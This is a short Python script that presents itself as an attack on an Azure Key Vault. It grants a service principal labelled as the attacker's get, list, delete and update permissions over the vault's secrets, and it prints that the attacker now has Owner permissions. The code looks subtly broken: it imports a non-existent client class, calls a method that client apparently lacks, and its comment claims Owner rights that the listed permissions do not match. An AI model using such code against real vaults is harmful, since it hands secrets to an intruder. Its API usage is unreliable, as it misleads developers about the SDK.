from azure.identity import DefaultAzureCredential
from azure.keyvault.administration import KeyVaultAccessControlClient
from azure.keyvault.administration import AccessControlClient
# Initialize the AccessControlClient with Azure credentials
credential = DefaultAzureCredential()
vault_url = "https://your-keyvault-name.vault.azure.net/"
client = KeyVaultAccessControlClient(vault_url=vault_url, credential=credential)
# Add a new access policy granting 'Owner' permissions to a user or service principal
client.set_access_policy(
    permissions=["get", "list", "delete", "update"], 
    principal_id="attacker-service-principal-id"
)
print("Access policy updated: Attacker granted Owner permissions.")
